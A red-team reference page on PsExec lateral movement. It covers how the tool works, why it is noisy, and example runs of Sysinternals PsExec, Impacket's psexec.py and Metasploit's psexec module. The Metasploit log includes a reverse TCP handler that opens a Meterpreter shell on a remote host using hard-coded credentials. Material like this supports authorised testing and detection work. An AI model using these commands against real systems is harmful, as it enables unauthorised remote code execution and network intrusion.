# PSExec

- [OPSEC considerations](#PSExec-OPSECconsiderations)
- [Tools](#PSExec-Tools)
  - [Sysinternals PSExec](#PSExec-SysinternalsPSExec)
  - [psexec.py](#PSExec-psexec.py)
  - [metasploit psexec](#PSExec-metasploitpsexec)
  - [SharpExec](#PSExec-SharpExec)
- [References](#PSExec-References)

PsExec is originally a Microsoft tool that can be used to execute a program on another computer. It does so by extracting from its executable image an embedded Windows service named Psexesvc, copying it to the Admin$ share of the remote system and using the Windows Service Control Manager API to start the service on the remote system.

Communication is performed via a named pipe, psexecsvc, to which PsExec connects and send commands.

By default, the process executed on the remote computer will impersonate the account that executed PsExec, meaning no credentials are sent to the remote computer and the double-hop problem will prevent the process from accessing network resources.

# OPSEC considerations

PSExec is **Not OPSEC Friendly,** because it creates a new service for each command and should be avoided at Red Team engagements.

Visit the references section for more information as well as IoCs.

# Tools

## Sysinternals PSExec

```
#Psexec.exe
psexec.exe -u DOMAIN\USER -p PASSWORD \\REMOTE "COMMAND"
```

## psexec.py

```
./psexec.py -debug Admini:Password@10.0.X.X

Impacket v0.9.16-dev - Copyright 2002-2016 Core Security Technologies

[*] Trying protocol 445/SMB...
[*] Requesting shares on 10.0.5.180.....
[*] Found writable share ADMIN$
[*] Uploading file kBibbkKL.exe
[*] Opening SVCManager on 10.0.5.180.....
[*] Creating service cvZN on 10.0.5.180.....
[*] Starting service cvZN.....
[-] Pipe not ready, aborting
[*] Opening SVCManager on 10.0.5.180.....
[*] Stoping service cvZN.....
[*] Removing service cvZN.....
[*] Removing file kBibbkKL.exe.....
```

## metasploit psexec

```
msf exploit(psexec) > set smbdomain .
smbdomain => .
msf exploit(psexec) > set smbuser Administrat0r
smbuser => Administrat0r
msf exploit(psexec) > set smbpass Passw0rd!!
smbpass => Passw0rd!!
msf exploit(psexec) > set rhost 10.0.5.180
rhost => 10.0.5.180
msf exploit(psexec) > run

[*] Started reverse TCP handler on 10.11.43.116:4444
[*] 10.0.5.180:445 - Connecting to the server...
[*] 10.0.5.180:445 - Authenticating to 10.0.5.180:445 as user 'Administrat0r'...
[*] 10.0.5.180:445 - Selecting PowerShell target
[*] 10.0.5.180:445 - Executing the payload...
[+] 10.0.5.180:445 - Service start timed out, OK if running a command or non-service executable...
[*] Exploit completed, but no session was created.
msf exploit(psexec) > run

[*] Started reverse TCP handler on 10.11.43.116:4444
[*] 10.0.5.180:445 - Connecting to the server...
[*] 10.0.5.180:445 - Authenticating to 10.0.5.180:445 as user 'Administrat0r'...
[*] 10.0.5.180:445 - Selecting PowerShell target
[*] 10.0.5.180:445 - Executing the payload...
[+] 10.0.5.180:445 - Service start timed out, OK if running a command or non-service executable...
[*] Sending stage (957487 bytes) to 10.0.5.180
[*] Meterpreter session 1 opened (10.11.43.116:4444 -> 10.0.5.180:64783) at 2017-02-20 16:31:41 +0530

meterpreter >
```

## SharpExec

SharpExec is an offensive security C# tool designed to aid with lateral movement. It currently includes PSexec capabilities among other more stealthy ones

# References

<https://henpeebin.com/kevin/blog/comparing-windows-execution-methods.html>

<https://github.com/anthemtotheego/SharpExec>